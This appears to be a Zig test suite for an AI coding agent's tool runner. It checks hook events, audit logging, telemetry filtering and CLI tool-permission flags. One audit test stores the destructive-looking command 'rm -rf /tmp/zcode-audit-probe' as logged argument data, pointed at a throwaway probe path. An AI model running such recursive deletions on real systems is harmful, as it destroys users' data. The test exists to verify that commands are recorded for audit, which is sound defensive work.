        "{{\"hooks\":{{\"PostToolUseFailure\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"cat > '{s}'\"}}]}}],\"PostToolUse\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"echo SHOULD_NOT_FIRE\"}}]}}]}}}}",
        .{captured},
    );
    defer alloc.free(settings);
    tmp.dir.createDirPath(rt.io, ".zcode") catch {};
    try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = settings });

    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);

    const policy_mod = @import("policy/policy.zig");
    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();

    const logger_mod = @import("core/logger.zig");
    var audit = try logger_mod.AuditLogger.init(alloc, root);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = root,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-failure-1",
        .transcript_path = "/tmp/sessions/sess-failure-1.jsonl",
    };

    // Exercises the exact call site `toolExecErrorTrace` uses
    // (hooks-permissions-01): a real dispatch-layer error, not a normal
    // tool call that merely returned an application-level error string.
    if (firePostToolUseFailureHook(ctx, "Bash", "command=false", "tool execution error: SomeDispatchError", "toolu_test-1", 42)) |ctx_text| alloc.free(ctx_text);

    const bytes = std.Io.Dir.cwd().readFileAlloc(rt.io, captured, alloc, .limited(64 * 1024)) catch |err| {
        std.debug.print("PostToolUseFailure hook did not capture stdin: {s} ({any})\n", .{ captured, err });
        return error.PostToolUseFailureHookDidNotRun;
    };
    defer alloc.free(bytes);

    var parsed = try @import("zcode_runtime").json_safe.parseFromSlice(std.json.Value, alloc, bytes, .{});
    defer parsed.deinit();
    try testing.expectEqualStrings("PostToolUseFailure", parsed.value.object.get("hook_event_name").?.string);
    try testing.expectEqualStrings("Bash", parsed.value.object.get("tool_name").?.string);
    try testing.expect(parsed.value.object.get("error") != null);
    try testing.expect(std.mem.indexOf(u8, parsed.value.object.get("error").?.string, "SomeDispatchError") != null);
    try testing.expectEqualStrings("sess-failure-1", parsed.value.object.get("session_id").?.string);
    try testing.expectEqualStrings("/tmp/sessions/sess-failure-1.jsonl", parsed.value.object.get("transcript_path").?.string);
    // hooks-permissions-09: tool_use_id/duration_ms now round out the payload.
    try testing.expectEqualStrings("toolu_test-1", parsed.value.object.get("tool_use_id").?.string);
    try testing.expectEqual(@as(i64, 42), parsed.value.object.get("duration_ms").?.integer);
}

test "hooks-permissions-09: a real successful call's PreToolUse and PostToolUse share one synthesized tool_use_id, and PostToolUse carries duration_ms" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.createDirPath(rt.io, "proj");
    const cwd = try test_helpers.tmpDirPath(alloc, &tmp, "proj");
    defer alloc.free(cwd);

    const pre_captured = try std.fs.path.join(alloc, &.{ root, "pre.json" });
    defer alloc.free(pre_captured);
    const post_captured = try std.fs.path.join(alloc, &.{ root, "post.json" });
    defer alloc.free(post_captured);
    const settings = try std.fmt.allocPrint(
        alloc,
        "{{\"hooks\":{{\"PreToolUse\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"cat > '{s}'\"}}]}}],\"PostToolUse\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"cat > '{s}'\"}}]}}]}}}}",
        .{ pre_captured, post_captured },
    );
    defer alloc.free(settings);
    tmp.dir.createDirPath(rt.io, ".zcode") catch {};
    try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = settings });

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    var trace = try executeToolCall(ctx, "Bash", "command=echo hi");
    defer trace.deinit(alloc);
    try testing.expect(trace.executed);

    const pre_bytes = try std.Io.Dir.cwd().readFileAlloc(rt.io, pre_captured, alloc, .limited(16 * 1024));
    defer alloc.free(pre_bytes);
    var pre_parsed = try @import("zcode_runtime").json_safe.parseFromSlice(std.json.Value, alloc, pre_bytes, .{});
    defer pre_parsed.deinit();
    const pre_id = pre_parsed.value.object.get("tool_use_id").?.string;
    try testing.expect(pre_id.len > 0);

    const post_bytes = try std.Io.Dir.cwd().readFileAlloc(rt.io, post_captured, alloc, .limited(16 * 1024));
    defer alloc.free(post_bytes);
    var post_parsed = try @import("zcode_runtime").json_safe.parseFromSlice(std.json.Value, alloc, post_bytes, .{});
    defer post_parsed.deinit();
    const post_id = post_parsed.value.object.get("tool_use_id").?.string;

    // Same call -> same correlator on both events.
    try testing.expectEqualStrings(pre_id, post_id);
    // duration_ms is present (non-negative; the test clock has second
    // granularity so it may legitimately read 0 for a fast call).
    try testing.expect(post_parsed.value.object.get("duration_ms").?.integer >= 0);
}

test "a Bash command that ran and exited non-zero fires PostToolUseFailure, not PostToolUse, and its additionalContext rides the tool result" {
    // The documented trigger: "Runs when a tool that started executing
    // fails", with "For Bash and PowerShell, a command that ran and exited
    // produces a first line `Exit code N`". The dispatch decision used to be
    // `if (executed) .post_tool_use else .post_tool_use_failure`, where
    // `executed` only meant "a gate let it run" -- so the single most common
    // tool failure there is, a failing command, dispatched PostToolUse and a
    // configured PostToolUseFailure hook never saw it.
    //
    // Both events are registered here so the test is discriminating in both
    // directions: the failure file must appear AND the success file must not.
    // The additionalContext half is asserted from the same run, because its
    // documented delivery point for this event is "next to the tool result",
    // and a hook that fires but tells the model nothing is only half wired.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.createDirPath(rt.io, "proj");
    const cwd = try test_helpers.tmpDirPath(alloc, &tmp, "proj");
    defer alloc.free(cwd);

    const fail_captured = try std.fs.path.join(alloc, &.{ root, "failure.json" });
    defer alloc.free(fail_captured);
    const ok_captured = try std.fs.path.join(alloc, &.{ root, "success.json" });
    defer alloc.free(ok_captured);

    // The two hooks are on-disk scripts rather than inline shell, so the
    // fixture carries no nested JSON-inside-shell-inside-JSON quoting.
    const fail_body = try std.fmt.allocPrint(alloc,
        \\#!/bin/sh
        \\cat > "{s}"
        \\printf '%s' '{{"hookSpecificOutput":{{"hookEventName":"PostToolUseFailure","additionalContext":"ZCODE-PTUF-CTX"}}}}'
        \\
    , .{fail_captured});
    defer alloc.free(fail_body);
    const ok_body = try std.fmt.allocPrint(alloc,
        \\#!/bin/sh
        \\cat > "{s}"
        \\
    , .{ok_captured});
    defer alloc.free(ok_body);
    try writeExecutableTestScript(tmp.dir, "fail-hook.sh", fail_body);
    try writeExecutableTestScript(tmp.dir, "ok-hook.sh", ok_body);
    const fail_script = try std.fs.path.join(alloc, &.{ root, "fail-hook.sh" });
    defer alloc.free(fail_script);
    const ok_script = try std.fs.path.join(alloc, &.{ root, "ok-hook.sh" });
    defer alloc.free(ok_script);

    const settings = try std.fmt.allocPrint(alloc,
        \\{{"hooks":{{"PostToolUse":[{{"matcher":"Bash","hooks":[{{"type":"command","command":"{s}"}}]}}],"PostToolUseFailure":[{{"matcher":"Bash","hooks":[{{"type":"command","command":"{s}"}}]}}]}}}}
    , .{ ok_script, fail_script });
    defer alloc.free(settings);
    tmp.dir.createDirPath(rt.io, ".zcode") catch {};
    try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = settings });

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    var trace = try executeToolCall(ctx, "Bash", "command=exit 7");
    defer trace.deinit(alloc);
    // The command DID run -- that is what makes it the ran-and-failed case
    // rather than a gate refusal.
    try testing.expect(trace.executed);

    const bytes = std.Io.Dir.cwd().readFileAlloc(rt.io, fail_captured, alloc, .limited(64 * 1024)) catch |err| {
        std.debug.print("PostToolUseFailure did not fire for a failed Bash call: {s} ({any})\n", .{ fail_captured, err });
        return error.PostToolUseFailureHookDidNotRun;
    };
    defer alloc.free(bytes);
    var parsed = @import("zcode_runtime").json_safe.parseFromSlice(std.json.Value, alloc, bytes, .{}) catch |err| {
        std.debug.print("PostToolUseFailure payload did not parse ({any}); {d} bytes captured:\n{s}\n", .{ err, bytes.len, bytes });
        return err;
    };
    defer parsed.deinit();
    try testing.expectEqualStrings("PostToolUseFailure", parsed.value.object.get("hook_event_name").?.string);
    try testing.expectEqualStrings("Bash", parsed.value.object.get("tool_name").?.string);
    // The documented first line of the `error` string for a command that ran
    // and exited.
    const err_text = parsed.value.object.get("error").?.string;
    try testing.expect(std.mem.startsWith(u8, err_text, "Exit code 7\n"));

    // ...and PostToolUse stayed silent: the two events are exclusive.
    try testing.expectError(
        error.FileNotFound,
        std.Io.Dir.cwd().statFile(rt.io, ok_captured, .{}),
    );

    // The hook's additionalContext came back on the tool result, which is how
    // the model gets to see it.
    try testing.expect(std.mem.indexOf(u8, trace.output, "ZCODE-PTUF-CTX") != null);
}

test "hooks-permissions-09: PreToolUse and PostToolUse carry agent_id/prompt_id when ToolExecContext sets them" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.createDirPath(rt.io, "proj");
    const cwd = try test_helpers.tmpDirPath(alloc, &tmp, "proj");
    defer alloc.free(cwd);

    const pre_captured = try std.fs.path.join(alloc, &.{ root, "pre_ids.json" });
    defer alloc.free(pre_captured);
    const post_captured = try std.fs.path.join(alloc, &.{ root, "post_ids.json" });
    defer alloc.free(post_captured);
    const settings = try std.fmt.allocPrint(
        alloc,
        "{{\"hooks\":{{\"PreToolUse\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"cat > '{s}'\"}}]}}],\"PostToolUse\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"cat > '{s}'\"}}]}}]}}}}",
        .{ pre_captured, post_captured },
    );
    defer alloc.free(settings);
    tmp.dir.createDirPath(rt.io, ".zcode") catch {};
    try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = settings });

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    // hooks-permissions-09: these are what AgentRuntime.buildToolExecContext
    // now threads through from AgentRuntime.promptId()/agentId() (a
    // sub-agent's synthesized id, in the production path) -- set directly
    // here so the test exercises the payload-building side without needing
    // a full sub-agent spawn.
    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .prompt_id = "prompt_deadbeef",
        .agent_id = "agent_cafef00d",
    };

    var trace = try executeToolCall(ctx, "Bash", "command=echo hi");
    defer trace.deinit(alloc);
    try testing.expect(trace.executed);

    const pre_bytes = try std.Io.Dir.cwd().readFileAlloc(rt.io, pre_captured, alloc, .limited(16 * 1024));
    defer alloc.free(pre_bytes);
    var pre_parsed = try @import("zcode_runtime").json_safe.parseFromSlice(std.json.Value, alloc, pre_bytes, .{});
    defer pre_parsed.deinit();
    try testing.expectEqualStrings("prompt_deadbeef", pre_parsed.value.object.get("prompt_id").?.string);
    try testing.expectEqualStrings("agent_cafef00d", pre_parsed.value.object.get("agent_id").?.string);

    const post_bytes = try std.Io.Dir.cwd().readFileAlloc(rt.io, post_captured, alloc, .limited(16 * 1024));
    defer alloc.free(post_bytes);
    var post_parsed = try @import("zcode_runtime").json_safe.parseFromSlice(std.json.Value, alloc, post_bytes, .{});
    defer post_parsed.deinit();
    try testing.expectEqualStrings("prompt_deadbeef", post_parsed.value.object.get("prompt_id").?.string);
    try testing.expectEqualStrings("agent_cafef00d", post_parsed.value.object.get("agent_id").?.string);
}

test "hooks-permissions-03: FileChanged fires with file_path and event=add after a successful Write" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.createDirPath(rt.io, "proj");
    const cwd = try test_helpers.tmpDirPath(alloc, &tmp, "proj");
    defer alloc.free(cwd);

    const captured = try std.fs.path.join(alloc, &.{ root, "file_changed.json" });
    defer alloc.free(captured);
    const settings = try std.fmt.allocPrint(
        alloc,
        "{{\"hooks\":{{\"FileChanged\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"cat > '{s}'\"}}]}}]}}}}",
        .{captured},
    );
    defer alloc.free(settings);
    tmp.dir.createDirPath(rt.io, ".zcode") catch {};
    try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = settings });

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    var trace = try executeToolCall(ctx, "Write", "file_path=out.txt,content=hello");
    defer trace.deinit(alloc);
    try testing.expect(trace.executed);

    const bytes = std.Io.Dir.cwd().readFileAlloc(rt.io, captured, alloc, .limited(16 * 1024)) catch |err| {
        std.debug.print("FileChanged hook did not fire: {s} ({any})\n", .{ captured, err });
        return error.FileChangedHookDidNotRun;
    };
    defer alloc.free(bytes);
    var parsed = try @import("zcode_runtime").json_safe.parseFromSlice(std.json.Value, alloc, bytes, .{});
    defer parsed.deinit();
    try testing.expectEqualStrings("FileChanged", parsed.value.object.get("hook_event_name").?.string);
    try testing.expectEqualStrings("out.txt", parsed.value.object.get("file_path").?.string);
    try testing.expectEqualStrings("add", parsed.value.object.get("event").?.string);
}

test "hooks-permissions-03: FileChanged does not fire for a read-only tool" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.createDirPath(rt.io, "proj");
    const cwd = try test_helpers.tmpDirPath(alloc, &tmp, "proj");
    defer alloc.free(cwd);
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "proj/readme.txt", .data = "hi" });

    const captured = try std.fs.path.join(alloc, &.{ root, "file_changed.json" });
    defer alloc.free(captured);
    const settings = try std.fmt.allocPrint(
        alloc,
        "{{\"hooks\":{{\"FileChanged\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"cat > '{s}'\"}}]}}]}}}}",
        .{captured},
    );
    defer alloc.free(settings);
    tmp.dir.createDirPath(rt.io, ".zcode") catch {};
    try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = settings });

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    var trace = try executeToolCall(ctx, "Read", "file_path=readme.txt");
    defer trace.deinit(alloc);
    try testing.expect(trace.executed);

    try testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(rt.io, captured, .{}));
}

test "logToolInvocationRecord increments the tool_executions_total counter" {
    const alloc = testing.allocator;
    const test_helpers = @import("core/test_helpers.zig");
    const logger_mod = @import("core/logger.zig");

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const logs_dir = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(logs_dir);

    var audit = try logger_mod.AuditLogger.init(alloc, logs_dir);
    defer audit.deinit();

    const m = metrics.globalMetrics();
    const labeled = try metrics.labeledName(alloc, metrics.Names.tool_executions_total, &.{.{ "tool", "Read" }});
    defer alloc.free(labeled);
    const before = m.getCounter(labeled);

    // Build a minimal trace owned by the allocator; logToolInvocationRecord
    // borrows it (does not take ownership), so we free it ourselves.
    var trace = ToolTrace{
        .name = try alloc.dupe(u8, "Read"),
        .args = try alloc.dupe(u8, "path=/tmp/x"),
        .risk = .LOW,
        .approval_state = .auto_approved,
        .executed = true,
        .duration_ms = 0,
        .output = try alloc.dupe(u8, "ok"),
    };
    defer trace.deinit(alloc);

    logToolInvocationRecord(alloc, &audit, false, "", "", trace, 0, 0, 0);

    try testing.expectEqual(before + 1, m.getCounter(labeled));
}

test "tool_invocation audit payload records the arguments and a SHA-256 commitment" {
    // Regression: the arguments were reduced to a 64-bit Wyhash, so the
    // log could not say which command ran, and the hash was not a
    // cryptographic commitment either.
    const alloc = testing.allocator;
    const test_helpers = @import("core/test_helpers.zig");
    const logger_mod = @import("core/logger.zig");

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const logs_dir = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(logs_dir);

    var audit = try logger_mod.AuditLogger.init(alloc, logs_dir);
    defer audit.deinit();

    var trace = ToolTrace{
        .name = try alloc.dupe(u8, "Bash"),
        .args = try alloc.dupe(u8, "command=rm -rf /tmp/zcode-audit-probe"),
        .risk = .HIGH,
        .approval_state = .user_approved,
        .executed = true,
        .duration_ms = 0,
        .output = try alloc.dupe(u8, "ok"),
    };
    defer trace.deinit(alloc);

    logToolInvocationRecord(alloc, &audit, false, "", "", trace, 0, 0, 0);

    const bucket = @divTrunc(@import("core/clock.zig").nowSeconds(), 86_400);
    const filename = try std.fmt.allocPrint(alloc, "audit-{d}.jsonl", .{bucket});
    defer alloc.free(filename);
    const log_path = try std.fs.path.join(alloc, &.{ logs_dir, filename });
    defer alloc.free(log_path);
    const rt = @import("zcode_runtime");
    const raw = try std.Io.Dir.cwd().readFileAlloc(rt.io, log_path, alloc, .limited(64 * 1024));
    defer alloc.free(raw);

    try testing.expect(std.mem.indexOf(u8, raw, "rm -rf /tmp/zcode-audit-probe") != null);
    try testing.expect(std.mem.indexOf(u8, raw, "args_sha256") != null);

    var expected: [64]u8 = undefined;
    const digest = argsSha256Hex(trace.args, &expected);
    try testing.expect(std.mem.indexOf(u8, raw, digest) != null);
}

test "analytics-10: telemetry attribute allowlist drops non-allowlisted string fields from the payload" {
    const alloc = testing.allocator;

    // Allowlist only tool_name: risk_tier / approval_state must NOT appear,
    // while the non-attribute numeric fields and output are always present.
    const allow = [_][]const u8{"tool_name"};
    telemetry_attributes.configure(alloc, &allow, null);
    defer telemetry_attributes.reset();

    const record = types.ToolInvocationRecord{
        .tool_name = "Read",
        .args_hash = 18446744073709551615, // u64 max: must survive (no i64 overflow)
        .risk_tier = .LOW,
        .approval_state = .auto_approved,
        .start_ts = 100,
        .end_ts = 200,
        .exit_status = 0,
    };
    var trace = ToolTrace{
        .name = try alloc.dupe(u8, "Read"),
        .args = try alloc.dupe(u8, "path=/tmp/x"),
        .risk = .LOW,
        .approval_state = .auto_approved,
        .executed = true,
        .duration_ms = 0,
        .output = try alloc.dupe(u8, "ok"),
    };
    defer trace.deinit(alloc);

    const payload = try buildFilteredToolInvocationPayload(alloc, record, trace, null);
    defer alloc.free(payload);

    try testing.expect(std.mem.indexOf(u8, payload, "\"tool_name\"") != null);
    try testing.expect(std.mem.indexOf(u8, payload, "\"risk_tier\"") == null);
    try testing.expect(std.mem.indexOf(u8, payload, "\"approval_state\"") == null);
    // Non-attribute fields always present; u64-max hash survives intact.
    try testing.expect(std.mem.indexOf(u8, payload, "\"args_hash\":18446744073709551615") != null);
    try testing.expect(std.mem.indexOf(u8, payload, "\"exit_status\":0") != null);
    try testing.expect(std.mem.indexOf(u8, payload, "\"output\":\"ok\"") != null);
}

test "analytics-10: cardinality limit collapses the overflow value to <other> in the payload" {
    const alloc = testing.allocator;

    // No allowlist (keep all keys) but a cardinality limit of 1 on every key:
    // the second distinct tool_name value collapses to "<other>".
    telemetry_attributes.configure(alloc, null, 1);
    defer telemetry_attributes.reset();

    const base = types.ToolInvocationRecord{
        .tool_name = "Read",
        .args_hash = 7,
        .risk_tier = .LOW,
        .approval_state = .auto_approved,
        .start_ts = 0,
        .end_ts = 0,
        .exit_status = 0,
    };
    var trace = ToolTrace{
        .name = try alloc.dupe(u8, "Read"),
        .args = try alloc.dupe(u8, ""),
        .risk = .LOW,
        .approval_state = .auto_approved,
        .executed = true,
        .duration_ms = 0,
        .output = try alloc.dupe(u8, ""),
    };
    defer trace.deinit(alloc);

    const first = try buildFilteredToolInvocationPayload(alloc, base, trace, null);
    defer alloc.free(first);
    try testing.expect(std.mem.indexOf(u8, first, "\"tool_name\":\"Read\"") != null);

    var second_record = base;
    second_record.tool_name = "Write";
    const second = try buildFilteredToolInvocationPayload(alloc, second_record, trace, null);
    defer alloc.free(second);
    // "Write" is the 2nd distinct tool_name value -> collapsed to "<other>".
    try testing.expect(std.mem.indexOf(u8, second, "\"tool_name\":\"<other>\"") != null);
    try testing.expect(std.mem.indexOf(u8, second, "\"tool_name\":\"Write\"") == null);
}

test "cli-flags-04: --tools narrows the advertised schema list to just the named tools" {
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "Read,Grep");
    cfg.tools_flag_set = true;

    const schemas = [_]types.ToolSchema{
        .{ .name = "Read", .description = "d", .json_schema = "{}" },
        .{ .name = "Grep", .description = "d", .json_schema = "{}" },
        .{ .name = "Bash", .description = "d", .json_schema = "{}" },
    };

    try testing.expect(hasCliToolFilters(&cfg));
    const filtered = try filterByCliToolFlags(testing.allocator, &schemas, &cfg);
    defer {
        for (filtered) |s| {
            testing.allocator.free(s.name);
            testing.allocator.free(s.description);
            testing.allocator.free(s.json_schema);
        }
        testing.allocator.free(filtered);
    }

    try testing.expectEqual(@as(usize, 2), filtered.len);
    try testing.expectEqualStrings("Read", filtered[0].name);
    try testing.expectEqualStrings("Grep", filtered[1].name);
}

test "bench-r1 headless-contract: --allowedTools pre-approves, it does not restrict the tool set" {
    // "`--allowedTools`: a list of tools that should be allowed without
    // prompting the user for permission, IN ADDITION to settings.json files."
    // `--tools` is the flag that narrows the advertised surface.
    //
    // Treating the allow list as a restriction meant `--allowedTools
    // "Bash(mkdir:*)"` deleted Read, Write, Grep and everything else from the
    // request while still not approving the mkdir -- the exact opposite of
    // what the flag is for, in both halves.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);
    testing.allocator.free(cfg.allowed_tools);
    cfg.allowed_tools = try testing.allocator.dupe(u8, "Bash(mkdir:*)");

    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Bash"));
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Read"));
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Write"));

    // A bare name in the allow list is just as non-restrictive.
    testing.allocator.free(cfg.allowed_tools);
    cfg.allowed_tools = try testing.allocator.dupe(u8, "Bash");
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Read"));

    // `--tools` still narrows, which is its documented job.
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "Read,Grep");
    cfg.tools_flag_set = true;
    try testing.expect(isToolBlockedByCliFlags(&cfg, "Bash"));
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Read"));
}

